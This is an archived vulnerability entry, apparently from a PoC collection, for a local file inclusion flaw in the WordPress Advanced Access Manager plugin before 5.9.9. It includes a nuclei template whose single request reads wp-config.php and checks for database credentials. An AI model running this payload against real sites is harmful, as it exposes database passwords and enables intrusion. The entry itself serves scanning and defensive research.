---
title: 'advanced-access-manager-lfi: WordPress Advanced Access Manager < 5.9.9 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Advanced Access Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/advanced-access-manager-lfi.yaml
biupoc_url: https://poc.biu.life/ti/ssLHfzhHvCyNCuPB6TNdXkuUhIbLn20X7_TQaOjj3m3HJiohdBZ5T991OpZUSmZq6yEzdf551FNTa3d0hOA5urbQdKn9uUQjL4NUsdd64J001d5HsofIevKkXrRSa2fzDYW0AEL1Ufg
references:
- https://wpscan.com/vulnerability/dfe62ff5-956c-4403-b3fd-55677628036b/
- https://github.com/Tuz-Wwsd/Advanced-Access-Manager-5.9.9-Exploit-file-download
- https://s4e.io/tools/wordpress-advanced-access-manager-local-file-inclusion
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/advanced-access-manager-plugin-lfi.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/advanced-access-manager/advanced-access-manager-5981-unauthenticated-arbitrary-file-read
- https://wpscan.com/plugin/advanced-access-manager/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/advanced-access-manager-lfi.yaml
- https://aamportal.com/
- https://wordpress.org/plugins/advanced-access-manager/
---

# advanced-access-manager-lfi: WordPress Advanced Access Manager < 5.9.9 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ssLHfzhHvCyNCuPB6TNdXkuUhIbLn20X7_TQaOjj3m3HJiohdBZ5T991OpZUSmZq6yEzdf551FNTa3d0hOA5urbQdKn9uUQjL4NUsdd64J001d5HsofIevKkXrRSa2fzDYW0AEL1Ufg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Advanced Access Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Advanced Access Manager versions before 5.9.9 are vulnerable to local file inclusion and allows attackers to download the wp-config.php file and get access to the database, which is publicly reachable on many servers.

## PoC

```yaml
id: advanced-access-manager-lfi

info:
  name: WordPress Advanced Access Manager < 5.9.9 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: |
    WordPress Advanced Access Manager versions before 5.9.9 are vulnerable to local file inclusion and allows attackers to download the wp-config.php file and get access to the database, which is publicly reachable on many servers.
  reference:
    - https://wpscan.com/vulnerability/9873
    - https://id.wordpress.org/plugins/advanced-access-manager/
    - https://wpscan.com/vulnerability/dfe62ff5-956c-4403-b3fd-55677628036b
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,lfi,wp,accessmanager,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/?aam-media=wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220657f8b815d24b53046db84eff7fa2e1692026d56714e873951e5139e787d8c5a022074819dd0053d2d72dc638c72a3ceac52c7d590a75cf3f74580c93ef667650c64:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_advanced-access-manager-lfi-wordpress-advanced-access-manager-5-9-9-local-file-inclusion.yaml`](../../pocs/2025/2025_advanced-access-manager-lfi-wordpress-advanced-access-manager-5-9-9-local-file-inclusion.yaml)


## 参考链接

- https://wpscan.com/vulnerability/dfe62ff5-956c-4403-b3fd-55677628036b/
- https://github.com/Tuz-Wwsd/Advanced-Access-Manager-5.9.9-Exploit-file-download
- https://s4e.io/tools/wordpress-advanced-access-manager-local-file-inclusion
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/advanced-access-manager-plugin-lfi.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/advanced-access-manager/advanced-access-manager-5981-unauthenticated-arbitrary-file-read
- https://wpscan.com/plugin/advanced-access-manager/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/advanced-access-manager-lfi.yaml
- https://aamportal.com/
- https://wordpress.org/plugins/advanced-access-manager/
